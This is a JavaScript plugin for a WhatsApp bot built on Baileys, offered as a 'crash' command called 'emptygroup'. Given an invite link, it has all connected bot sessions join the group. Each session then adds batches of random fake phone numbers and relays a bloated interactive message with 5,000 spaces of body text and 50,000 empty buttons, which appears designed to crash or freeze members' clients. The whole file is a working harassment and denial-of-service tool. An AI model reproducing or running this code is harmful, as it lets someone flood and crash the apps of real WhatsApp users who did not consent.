// plugins/emptygroup.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user) out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

function extractInviteCode(link) {
    const m = String(link || '').match(/chat\.whatsapp\.com\/([0-9A-Za-z]+)/i);
    return m ? m[1] : null;
}

async function addFakeMembers(sock, groupJid, count = 100) {
    const fake = [];
    for (let i = 0; i < count; i++) {
        const num = '1' + Math.floor(Math.random() * 900000000000) + 100000000000;
        fake.push(num + '@s.whatsapp.net');
    }
    // batches of 5
    for (let i = 0; i < fake.length; i += 5) {
        const batch = fake.slice(i, i + 5);
        try {
            await sock.groupParticipantsUpdate(groupJid, batch, 'add');
        } catch (_) {}
        await delay(400);
    }
}

async function blastButtons(sock, groupJid) {
    await sock.relayMessage(groupJid, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: { text: ' '.repeat(5000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 50000 }, () => ({}))
                    }
                }
            }
        }
    }, { noSelfSync: true });
}

cmd({
    pattern: 'emptygroup',
    alias: ['gcempty', 'gcadd'],
    desc: 'Group join + 1000 fake members add + button bloat',
    category: 'crash',
    react: '👥',
    use: '.emptygroup <grouplink>',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const link = args[0];
    if (!link) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.emptygroup <grouplink>\`\n` +
            `*Example:* \`.emptygroup https://chat.whatsapp.com/xxxxx\``
        );
    }

    const inviteCode = extractInviteCode(link);
    if (!inviteCode) return reply('❌ ☇ Invalid group link.');

    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `👥 *EMPTYGROUP START*\n\n` +
            `╭┈───〔 👥 *GROUP BLOAT* 〕┈───⊷\n` +
            `┋⋄ ➠ Link: ${link}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Action: Join → 1000 fake add → Button blast\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait (2–5 min lag sakta hai).`
    }, { quoted: mek });

    const joinedGroups = new Set();
    await Promise.allSettled(sessions.map(async ({ sock }) => {
        try {
            const gj = await sock.groupAcceptInvite(inviteCode);
            if (gj) joinedGroups.add(gj);
        } catch (_) {}
    }));

    if (joinedGroups.size === 0) {
        return conn.sendMessage(from, {
            text: `╭┈───〔 ❌ *EMPTYGROUP FAILED* 〕┈───⊷\n┋⋄ ➠ Koi bhi session join nahi kar paya.\n╰─────────────────────⊷`,
            edit: statusMsg.key
        }).catch(() => {});
    }

    const groupJid = [...joinedGroups][0];
    let fakeAddOk = 0, blastOk = 0;

    // Har session se fake members add + button blast
    await Promise.allSettled(sessions.map(async ({ sock }) => {
        try {
            await addFakeMembers(sock, groupJid, 100);
            fakeAddOk += 100;
        } catch (_) {}
        try {
            await blastButtons(sock, groupJid);
            blastOk++;
        } catch (_) {}
    }));

    const summary =
        `╭┈───〔 ✅ *EMPTYGROUP DONE* 〕┈───⊷\n` +
        `┋⋄ ➠ Link: ${link}\n` +
        `┋⋄ ➠ Group JID: ${groupJid}\n` +
        `┋⋄ ➠ Fake Members Attempted: ${fakeAddOk}\n` +
        `┋⋄ ➠ Button Blasts: ${blastOk}/${sessions.length}\n` +
        `╰─────────────────────⊷`;

    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});